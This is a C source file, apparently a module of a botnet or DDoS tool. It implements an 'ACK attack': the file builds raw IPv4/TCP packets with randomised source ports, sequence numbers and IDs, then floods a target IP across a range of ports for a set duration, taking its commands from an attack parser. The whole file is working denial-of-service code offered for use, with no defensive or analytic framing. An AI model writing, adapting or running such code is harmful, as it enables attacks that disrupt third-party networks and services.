#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <time.h>
#include "../attack_parser.h"
#include "../network/raw_socket.h"

void execute_ack_attack(const AttackCommand* cmd) {
    int sock = init_raw_socket();
    if (sock < 0) return;
    
    struct sockaddr_in dest;
    memset(&dest, 0, sizeof(dest));
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = cmd->target_ip;
    dest.sin_port = htons(cmd->target_port);
    
    time_t start = time(NULL);
    int packet_count = 0;
    
    while (time(NULL) - start < cmd->duration) {
        for (int port_scan = cmd->target_port - 10; port_scan <= cmd->target_port + 10; port_scan++) {
            if (port_scan < 1 || port_scan > 65535) continue;
            
            dest.sin_port = htons(port_scan);
            for (int i = 0; i < 5; i++) {
                send_ack_scan_packet(sock, &dest);
                packet_count++;
            }
        }
        usleep(100000);
    }
    close(sock);
}

void send_ack_scan_packet(int sock, struct sockaddr_in* dest) {
    char packet[1500];
    struct iphdr *ip = (struct iphdr*)packet;
    struct tcphdr *tcp = (struct tcphdr*)(packet + sizeof(*ip));
    
    ip->version = 4;
    ip->ihl = 5;
    ip->tos = 0;
    ip->tot_len = htons(sizeof(*ip) + sizeof(*tcp));
    ip->id = htons(rand() % 65535);
    ip->frag_off = 0;
    ip->ttl = 64;
    ip->protocol = IPPROTO_TCP;
    ip->saddr = INADDR_ANY;
    ip->daddr = dest->sin_addr.s_addr;
    ip->check = 0;
    
    tcp->source = htons(rand() % 65535);
    tcp->dest = dest->sin_port;
    tcp->seq = htonl(rand());
    tcp->ack_seq = htonl(rand());
    tcp->doff = 5;
    tcp->ack = 1;
    tcp->syn = 0;
    tcp->rst = 0;
    tcp->psh = 0;
    tcp->fin = 0;
    tcp->urg = 0;
    tcp->window = htons(1024);
    tcp->check = 0;
    tcp->urg_ptr = 0;
    
    send_raw_packet(sock, packet, sizeof(*ip) + sizeof(*tcp), dest);
}
